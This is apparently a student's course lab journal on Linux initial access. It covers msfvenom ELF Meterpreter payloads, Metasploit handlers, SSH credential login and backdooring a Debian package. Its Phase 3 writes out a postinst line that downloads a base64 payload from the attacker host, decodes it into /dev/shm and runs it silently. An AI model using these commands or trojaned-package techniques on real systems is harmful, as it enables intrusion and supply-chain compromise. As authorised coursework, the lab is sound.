# Week 10 - Initial Access on Linux

## Overview

This lab focuses on three Linux initial-access methods: executing an ELF Meterpreter payload, modifying a Debian package's installation script, and logging in through SSH with valid credentials. I also compare Linux Meterpreter enumeration commands with the Windows commands used in earlier labs. All work is limited to my assigned SEC-335 container and Kali VM.

> **Lab status:** In progress. Replace `[RECORD RESULT]` and screenshot placeholders with evidence from the actual lab. Commands marked `<...>` require values from my own environment.

## Lab Environment

| Component | Verified configuration |
| --- | --- |
| Course Linux container | `ws-13`, logged in as `tcarpenter` from my Windows desktop |
| Course container's EasyTier address | `192.168.77.50/24` (`tun0`) |
| Course container's local address | `192.168.200.23/24` |
| Kali VM (attacker/C2) | `champuser@kali` |
| Kali's regular interface | `eth0` — `10.0.17.44/24` |
| Kali's EasyTier interface | `tun0` — `192.168.77.60/24` |
| Additional EasyTier peers | `192.168.77.1` and `192.168.77.80` (`ws-13-web-lab1`) |
| EasyTier network | `ws-13` — instructor-provided configuration |
| Tools | EasyTier, OpenSSH, Metasploit, `msfvenom`, Python HTTP server, `dpkg-deb` |

**Network note:** My Kali VM and course container are on different networks. I initially managed `ws-13` through SSH from my Windows desktop. EasyTier now provides a private connection between Kali (`192.168.77.60`) and `ws-13` (`192.168.77.50`). The successful ping visible in my Kali screenshot was to `192.168.3.250`, **not** `192.168.77.50`; a direct ping to the container's EasyTier address is still the recommended final check.

**Lab status:** Phase 1 EasyTier configuration is working based on the peer and interface output. Phases 2–5 are in progress. Fill in the remaining results and insert screenshots after performing each task. Never paste the course EasyTier secret or the shared account password into a public GitHub page.

---

## Phase 1 - Configuring EasyTier and Connecting Kali to the Course Container

### 1. Access `ws-13` from my Windows desktop

**What I did:** Since Kali cannot directly reach the course's original SSH network, I used my Windows desktop to access my assigned Linux container. Once logged in, I confirmed I was working on `ws-13` as `tcarpenter`.

```powershell
# Run on WINDOWS DESKTOP: use the assigned course SSH host and port
ssh -p <COURSE_SSH_PORT> tcarpenter@<COURSE_SSH_HOST>
```

```bash
# Run INSIDE the ws-13 SSH session
hostname
whoami
ip -br addr
```

**Observed:** The course container was `ws-13`. Its existing interface list included `tun0` with `192.168.77.50/24` and `eth0@if284` with `192.168.200.23/24`.

**Screenshot 1 — Initial access:** `[INSERT: Windows SSH session showing ws-13 and IP addresses]`

### 2. Check EasyTier on `ws-13` before installing anything

**What I did:** I initially attempted the EasyTier install command given in the instructions:

```bash
curl -fsSL 'https://github.com/EasyTier/EasyTier/blob/main/script/install.sh?raw=true' | sudo bash -s install
```

```bash
systemctl list-unit-files | grep -i easytier
systemctl list-units --all | grep -i easytier
sudo systemctl status easytier.service --no-pager
sudo /opt/easytier/easytier-cli peer
ip -br addr
```

**Observed:** `easytier.service` was already **enabled and active (running)** on `ws-13`. The peer list showed the container at `192.168.77.50`, an additional peer at `192.168.77.1`, and `ws-13-web-lab1` at `192.168.77.80`. I did **not** replace the working service file on the container.

**Screenshot 2 — Existing EasyTier service:** `[INSERT: ws-13 systemctl status and peer list]`

### 3. Setup the EasyTier on kali

**What I did:** On the Kali VM, I checked the installed EasyTier units, interfaces, and configuration.

**Install EasyTier on kali**

```bash
curl -fsSL 'https://github.com/EasyTier/EasyTier/blob/main/script/install.sh?raw=true' | sudo bash -s install
```

```bash
systemctl list-units --all | grep -i easytier
sudo systemctl status easytier@default.service --no-pager
sudo systemctl cat easytier@default.service
sudo cat /opt/easytier/config/default.conf
sudo /opt/easytier/easytier-cli peer
ip -br addr
ip route
ping -c 4 1.1.1.1
```

**Observed:** Kali's `easytier@default.service` was running, but its configuration used `network_name = "default"` and `network_secret = "default"`, with only a generic public peer. The EasyTier peer list showed Kali alone, and there was no EasyTier `tun0` address. Kali's normal network interface was `eth0` at `10.0.17.44/24`, and its internet connection worked. This confirmed that the problem was the VPN configuration, not Kali's general connectivity.

**Screenshot 3 — Kali before the fix:** 

<img width="670" height="165" alt="image" src="https://github.com/user-attachments/assets/de1875b2-f18c-4ceb-b926-8d55e3fac917" />


### 4. Replace Kali's default service with the instructor-provided configuration

**What I did:** I downloaded the assigned `bran-james-easytier.service` file from the instructor and placed it in my Kali `~/Downloads` directory. The file configures the `ws-13` network and assigns `192.168.77.60` to Kali. I kept its private network secret out of this public journal.

```bash
# Run on KALI
cd ~/Downloads
ls -l bran-james-easytier.service
sudo cp /opt/easytier/config/default.conf /opt/easytier/config/default.conf.bak
sudo systemctl stop easytier@default.service
sudo systemctl disable easytier@default.service
sudo cp bran-james-easytier.service /etc/systemd/system/easytier.service
sudo chmod 644 /etc/systemd/system/easytier.service
sudo systemctl daemon-reload
sudo systemctl enable easytier.service
sudo systemctl start easytier.service
sudo systemctl status easytier.service --no-pager
```

**Important:** I did not run `systemctl remove`, since it is **not a valid systemctl subcommand**. I also did not delete the existing `easytier@.service` unit or alter the working service on `ws-13`. The downloaded file's location must match the actual directory used on Kali.

**Screenshot 4 — Kali service replacement:** 

<img width="589" height="248" alt="image" src="https://github.com/user-attachments/assets/c02124fd-5633-4595-b343-23ccdb4bdaf6" />

### 5. Verify the new EasyTier connection

**What I did:** After restarting Kali's EasyTier service with the instructor-provided file, I checked the peer list and IP addresses.

```bash
# Run on KALI
sudo /opt/easytier/easytier-cli peer
ip -br addr
```

**Observed:** Kali now had `192.168.77.60/24` on `tun0`. The peer table showed:

| EasyTier IP | Hostname shown | Connection |
| --- | --- | --- |
| `192.168.77.60/24` | `kali` | Local |
| `192.168.77.1/24` | `ws-13` | p2p, TCP |
| `192.168.77.50/24` | `ws-13` | relay |
| `192.168.77.80/24` | `ws-13-web-lab1` | p2p, UDP |

All three remote peer rows displayed **0.0% loss**. This verifies that Kali has joined the course EasyTier overlay. The `UNKNOWN` label on `tun0` does not, by itself, mean the tunnel has failed.

I also pinged `192.168.3.250` successfully, but that is **not** the EasyTier IP of the course container. To verify target reachability directly, the correct test is:

```bash
ping -c 4 192.168.77.50
nc -vz 192.168.77.50 22
```

The `nc` command checks TCP port 22 only; it should not be confused with the external SSH port used from Windows. Record whether port 22 is open on the EasyTier interface before proceeding.

<img width="322" height="165" alt="image" src="https://github.com/user-attachments/assets/7b275b63-1402-45a2-a646-b5910f4b1fec" />

### 6. Check the SSH server on Kali

**What I did:** The instructor also requires checking that Kali has an SSH server. This is separate from the SSH client I used on Windows.

```bash
ps -ef | grep '[s]shd'
```

If the server is not installed or active:

```bash
sudo apt update
sudo apt install openssh-server
sudo systemctl enable ssh
sudo systemctl start ssh
sudo systemctl status ssh --no-pager
```

**Result:** 

<img width="512" height="82" alt="image" src="https://github.com/user-attachments/assets/a60dc152-e4ae-4db6-9f26-6e86d8e8c5cd" />

**Phase 1 outcome:** EasyTier is now configured on Kali using the correct course network and peers. The container's existing EasyTier service was left intact.

---

## Phase 2 - Linux ELF Backdoor and Meterpreter Enumeration

### 1. Generate the ELF file

**Procedure (not yet completed):** I will use `msfvenom` on Kali to generate a Linux x64 Meterpreter reverse TCP executable. The format is `elf` rather than the `exe` format used in earlier Windows exercises.

```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.77.60 LPORT=<C2_PORT> -f elf -o backdoor
file backdoor
ls -lh backdoor
```

| Argument | Meaning |
| --- | --- |
| `linux/x64/meterpreter/reverse_tcp` | Linux Meterpreter reverse TCP payload |
| `LHOST` | Kali's IP reachable from the target (not necessarily its other interface IP) |
| `LPORT` | Selected listening port; must match the handler |
| `-f elf` | Linux executable output format |
| `-o backdoor` | Output file |

**Screenshot 7 — Payload creation:** <img width="509" height="170" alt="image" src="https://github.com/user-attachments/assets/a60cd00a-3fea-4fad-bdcf-c6816fb0b79b" />

### 2. Configure the listener and serve the file

**Procedure (not yet completed):** Start a Metasploit handler on Kali using the same payload, IP, and port selected when generating the ELF file. The following commands are run at the `msf6 >` prompt, **not** in the Linux shell.

```text
msfconsole
use exploit/multi/handler
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set LHOST 192.168.77.60
set LPORT <C2_PORT>
show options
run
```

In another Kali terminal, I served the directory containing the generated ELF file:

```bash
cd <DIRECTORY_CONTAINING_BACKDOOR>
python3 -m http.server 8000 --bind 0.0.0.0
```

On **my assigned container only**, I downloaded and executed the test file:

```bash
curl -f http://192.168.77.60:8000/backdoor -o /tmp/backdoor
chmod +x /tmp/backdoor
/tmp/backdoor
```

`8000` is the **download server port**, while `<C2_PORT>` is the **reverse connection port**. They serve different purposes and do not need to be the same.

If the callback does not arrive, I will first confirm connectivity and that the payload and handler use the same IP, port, and payload type. A successful download alone does not confirm a Meterpreter session.

### 3. Verify Meterpreter access

**Evidence required:** The assignment requires showing `hostname` running through the Metasploit session. After connecting, I can open a system shell from Meterpreter, run `hostname`, and return to Meterpreter.

```text
meterpreter > shell
$ hostname
$ exit
```

**Result:** 

<img width="472" height="164" alt="image" src="https://github.com/user-attachments/assets/fbc99fda-49ec-45dc-b2a0-96c82ce4e28f" />


### 4. Test six enumeration commands

**To complete:** Test six Meterpreter commands to see which Windows commands also work in my Linux session. The table below lists proposed commands; I will only mark results after testing them.

| Meterpreter command | Worked on Linux? | What happened |
| --- | --- | --- |
| `sysinfo` | `[Y/N]` | `[RECORD RESULT]` |
| `getuid` | `[Y/N]` | `[RECORD RESULT]` |
| `getpid` | `[Y/N]` | `[RECORD RESULT]` |
| `ps` | `[Y/N]` | `[RECORD RESULT]` |
| `ipconfig` | `[Y/N]` | `[RECORD RESULT]` |
| `shell` | `[Y/N]` | `[RECORD RESULT]` |

**What this demonstrates:** Meterpreter features differ by payload and operating system. I will record actual errors or limitations rather than assuming Linux supports every Windows command.

**Screenshot 9 — Enumeration:** `[INSERT: tested Meterpreter commands and their output]`

<img width="281" height="95" alt="image" src="https://github.com/user-attachments/assets/8c642e14-00df-4c44-8c53-63ac73dc5294" />
<img width="407" height="351" alt="image" src="https://github.com/user-attachments/assets/77a9728d-aae9-4367-a0df-1ace5b9cc3cf" />
<img width="521" height="391" alt="image" src="https://github.com/user-attachments/assets/7e5fd002-99ad-413b-b16d-33223a128817" />
<img width="194" height="103" alt="image" src="https://github.com/user-attachments/assets/838f89a3-885a-4ca2-bd05-53689ce4574d" />


---

## Phase 3 - Modify a Debian Package

### 1. Obtain and extract a legitimate package

**To complete:** Obtain a legitimate `.deb` package from its project's download source. The instructor uses `waveterm-linux-amd64-0.14.5.deb` as an example; the filename below must match the file I actually downloaded.

```bash
ls -lh *.deb
dpkg-deb --info waveterm-linux-amd64-0.14.5.deb
dpkg-deb -R waveterm-linux-amd64-0.14.5.deb waveterm-linux-amd64-0.14.5
cd waveterm-linux-amd64-0.14.5/DEBIAN
ls -la
```

**What this shows:** `dpkg-deb -R` extracts package content and control files. The `DEBIAN` directory may contain maintainer scripts such as `postinst`, which can run during installation. `postinst` is not guaranteed to be present in every package.

**Screenshot 10 — Extraction:** `[INSERT: package metadata and DEBIAN directory contents]`

### 2. Inspect the `postinst` script

**To complete:** Check whether the package has a post-installation script and opened it for examination.

```bash
ls -l postinst
nano postinst
```

**What this demonstrates:** Debian packages can run installation-time scripts, often with administrative privileges when installed with `sudo dpkg -i`. The course exercise modifies this step so a laboratory callback runs during installation. The actual added line and the results must be documented after testing; an empty or missing `postinst` requires creating a correctly formatted, executable shell script rather than assuming a script exists.

**Screenshot 11 — Installation script:** `[INSERT: DEBIAN/postinst showing the actual changes made in the lab]`

### 3. Stage the lab file and prepare the package

**To complete:** The instructor's example stages an encoded version of the Linux ELF file from Kali. Encoding changes how it is transferred, not what the executable does. The command below is run on Kali from the directory containing the previously generated `backdoor` file.

```bash
base64 backdoor > y.b
python3 -m http.server 4000 --bind 0.0.0.0
```

The original lab instructions use a command in `postinst` that retrieves and decodes `y.b` into `/dev/shm/runrun` and runs it. For the course-controlled test, the command is:

```bash
curl -fsS http://192.168.77.60:4000/y.b 2>/dev/null | base64 -d > /dev/shm/runrun 2>/dev/null && chmod +x /dev/shm/runrun && /dev/shm/runrun >/dev/null 2>&1 &
```

I must replace `192.168.77.60` before inserting it. I will place the command **before any final `exit 0`** in the existing `postinst` script so it is not skipped. If the package has no `postinst`, I must create a valid shell script beginning with `#!/bin/sh`, then make it executable:

```bash
chmod 755 postinst
head -n 2 postinst
```

I will confirm that my target can reach the HTTP server and inspect the actual file contents before testing. Because the command backgrounds the program and silences its output, a failed download may not generate an obvious installation error. The downloaded file and handler must match the ELF payload created earlier.

**Important correction:** `/dev/shm` is memory-backed storage, but files placed there are still visible to filesystem searches while they exist. This is **not** equivalent to a truly fileless payload.

### 4. Back up and rebuild the package

**To complete:** After saving the modified installation script, I returned to the parent directory, preserved the original package, rebuilt the modified version, and checked its metadata.

```bash
cd ../..
mv waveterm-linux-amd64-0.14.5.deb waveterm-linux-amd64-0.14.5.deb.bk
dpkg-deb -b waveterm-linux-amd64-0.14.5
dpkg-deb --info waveterm-linux-amd64-0.14.5.deb
dpkg-deb --ctrl-tarfile waveterm-linux-amd64-0.14.5.deb | tar -tvf -
```

If the rebuilt package is named differently, I will use the actual generated filename for the install command.

**Screenshot 12 — Rebuild:** `[INSERT: rebuilt package and metadata check]`

### 5. Install and verify

**To complete:** Test the modified package on my assigned container while monitoring the C2 handler configured for the ELF payload. I used the actual rebuilt package filename:

```bash
sudo dpkg -i waveterm-linux-amd64-0.14.5.deb
```

**Result:** `[RECORD WHETHER INSTALLATION COMPLETED, WHETHER A CALLBACK ARRIVED, AND ANY ERROR OUTPUT]`

**Screenshot 13 — Package installation:** `[INSERT: dpkg installation output]`

**Screenshot 14 — C2 result:** `[INSERT: actual callback/session result]`

**Required video evidence:** `[INSERT LINK TO VIDEO SHOWING THE .deb INSTALLATION AND C2 CALLBACK]`

### 6. Clean up the test file

**To complete:** Remove the temporary test executable from the memory-backed filesystem after testing.

```bash
sudo rm -f /dev/shm/runrun
```

---

## Phase 4 - SSH Access with Known Credentials

### 1. Identify the assigned SSH service

**To complete:** Verify that the SSH port of my assigned container was reachable from Kali before testing the course-authorized credentials.

```bash
nc -vz 192.168.77.50 22
```

**What this shows:** A successful TCP connection means the SSH port is reachable; it does not prove that a username and password are valid.

### 2. Configure Metasploit's SSH login module

**To complete:** Load the module and checked its options. All `use`, `set`, `show options`, and `run` lines below are entered **inside Metasploit**.

```text
msfconsole
use auxiliary/scanner/ssh/ssh_login
show options
set RHOSTS 192.168.77.50
set RPORT 22
set USERNAME <ASSIGNED_COURSE_USERNAME>
set PASSWORD <COURSE_PASSWORD>
show options
run
```

I used only my assigned container and credentials provided for the course. I have not published the shared course password in this public wiki.

**Screenshot 15 — SSH module:** `[INSERT: Metasploit module options; redact password if visible]`

### 3. Check the session

**To complete:** Check whether Metasploit opens a session using the supplied SSH credentials.

```text
sessions
```

**Result:** `[RECORD SESSION ID, TARGET, AND WHETHER AUTHENTICATION SUCCEEDED]`

**Screenshot 16 — REQUIRED, sessions:** `[INSERT: Metasploit sessions output]`

**What this demonstrates:** Initial access can result from valid credentials, even without exploiting a software vulnerability. This lab simulates that situation with an authorized account.

---

## Phase 5 - Verification and Cleanup

### Evidence checklist

| Requirement | Evidence | Result |
| --- | --- | --- |
| EasyTier peer connectivity | Screenshot 5 | `[PASS / NOT YET]` |
| ELF Meterpreter session and `hostname` | Screenshot 8 | `[PASS / NOT YET]` |
| Six Linux Meterpreter commands | Table and Screenshot 9 | `[PASS / NOT YET]` |
| Debian package extract and rebuild | Screenshots 7–9 | `[PASS / NOT YET]` |
| Debian package installation and callback | Screenshots 10–11 and video | `[PASS / NOT YET]` |
| SSH login module and session | Screenshots 12–13 | `[PASS / NOT YET]` |

### Cleanup

**To complete:** After testing, remove temporary files, ended lab sessions, and restored the clean package where applicable. I checked running processes to confirm no unnecessary lab executables remained.

```bash
rm -f /tmp/backdoor
sudo rm -f /dev/shm/runrun
ps -ef | grep -E '[b]ackdoor|[r]unrun'
```

If restoring the original `.deb`, I copied the backed-up file to a name ending in `.deb` before reinstalling it:

```bash
cp waveterm-linux-amd64-0.14.5.deb.bk waveterm-clean.deb
sudo dpkg -i waveterm-clean.deb
```

In Metasploit, I will stop only the listeners and sessions I created for this exercise rather than indiscriminately terminating unrelated sessions.

**Screenshot 17 — Cleanup:** `[INSERT: cleanup and final verification, if required]`

---

## Conclusion

This lab explores three different routes to initial access on Linux. Generating an ELF payload highlights the difference between Linux and Windows executable formats and shows how a Meterpreter connection depends on correct network and handler settings. Examining and rebuilding a Debian package demonstrates why installation scripts must be treated as privileged code and why software distribution integrity matters. Finally, testing SSH credentials shows that a valid account can provide access without a software vulnerability.

The main takeaway will be that successful initial access depends on more than running a command: the target address, listening ports, operating-system format, file permissions, package behavior, and authentication settings all need to match the environment. I will finish this section with the real output and screenshots from my assigned container rather than reporting unverified results.
